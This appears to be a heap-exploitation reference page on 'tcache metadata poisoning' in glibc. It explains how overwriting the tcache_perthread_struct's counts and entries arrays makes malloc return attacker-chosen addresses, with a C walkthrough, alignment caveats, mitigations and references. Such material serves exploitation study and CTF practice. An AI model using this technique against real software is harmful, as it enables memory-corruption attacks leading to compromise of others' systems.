# tcache metadata poisoning

> Corrupt the `tcache_perthread_struct` itself (its `counts`/`entries` arrays) so the allocator hands out attacker-chosen pointers for every size class at once.

## Mechanism

!!! note "Invariant abused: the per-thread `tcache_perthread_struct` is itself a heap chunk and is fully trusted"
    The tcache bookkeeping lives in one heap-allocated control structure, the
    first chunk on the thread's heap:

    ```c
    typedef struct tcache_perthread_struct
    {
      uint16_t counts[TCACHE_MAX_BINS];      /* TCACHE_MAX_BINS == 64 */
      tcache_entry *entries[TCACHE_MAX_BINS];
    } tcache_perthread_struct;

    static __thread tcache_perthread_struct *tcache = NULL;
    ```

    `tcache_get`/`tcache_put` read and write these arrays directly:

    ```c
    e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
    tcache->entries[tc_idx] = e;
    ++(tcache->counts[tc_idx]);
    ```

    Whereas plain `tcache-poisoning` forges the `next` of a *freed chunk*,
    metadata poisoning forges the **`entries` head pointers and `counts`** of
    the control struct. Because `entries[tc_idx]` is the *raw, unmangled* list
    head (only `next` links inside chunks are mangled by `PROTECT_PTR`), writing
    `entries[tc_idx]` directly sets where the **next** `malloc` of that size is
    returned — no safe-linking dance required for that first pop. Bumping a
    `counts[tc_idx]` makes the allocator believe a bin is non-empty so it takes
    the tcache fast path. Controlling the whole struct turns malloc into an
    arbitrary-address allocator for every size class simultaneously.

## Walkthrough

The `tcache_perthread_struct` is the very first chunk on the heap (size
`0x290` on 64-bit), so an early UAF/overflow that reaches it, or a
`tcache-poisoning` that returns a pointer *to* it, lets you overwrite its
fields.

```c
// 1. Obtain a write handle to the tcache control struct.
//    e.g. poison a freed 0x290 chunk's next to point at the heap base,
//    or free the very first allocation and reclaim it.
uint16_t *counts   = (uint16_t*)tcache_struct;          // counts[64]
void    **entries  = (void**)(tcache_struct + 0x80);    // entries[64]

// 2. Forge a bin: make the size-0x40 bin (tc_idx) claim one ready chunk
size_t tc_idx = 2;                  // (0x40 user size class)
counts[tc_idx]  = 1;                // pretend the bin is non-empty
entries[tc_idx] = (void*)target;    // head -> arbitrary address (unmangled!)

// 3. Allocate: tcache_get pops `target` directly.
void *p = malloc(0x40);             // returns `target`
```

**Expected output:** `p == target`. Because `entries[]` is the *list head*
(not an in-chunk `next`), no `PROTECT_PTR` mangling applies to this first pop,
so a heap leak is unnecessary for the initial arbitrary allocation.

??? example "Why it generalizes"
    Setting `counts[i]` and `entries[i]` for several `i` lets one corruption of
    the control struct service many different `malloc(size)` requests, each at a
    chosen address — effectively a global allocation primitive rather than a
    one-shot poison.

!!! warning "`tcache_get` still checks alignment"
    The popped head must satisfy `aligned_OK`, else
    `malloc(): unaligned tcache chunk detected` fires. The forged `entries[i]`
    must be 16-byte aligned.

## Mitigation

- Safe-Linking protects in-chunk `next` links but **not** the `entries[]`
  heads in the control struct, so this path is unaffected by pointer mangling.
- `aligned_OK` in `tcache_get` rejects misaligned forged heads.
- Heap layout that places the control struct unpredictably, or guard pages,
  raises the cost of reaching it; glibc itself does not isolate it.

## References

- [glibc 2.35 malloc.c — tcache_perthread_struct / tcache_put](https://github.com/bminor/glibc/blob/glibc-2.35/malloc/malloc.c)
- [CTF-Wiki — tcache attack (perthread struct hijack)](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/tcache-attack/)
- [karimmuya — GLIBC Heap Exploitation: The Tcache](https://karimmuya.github.io/2022/04/10/exploiting_tcaches.html)
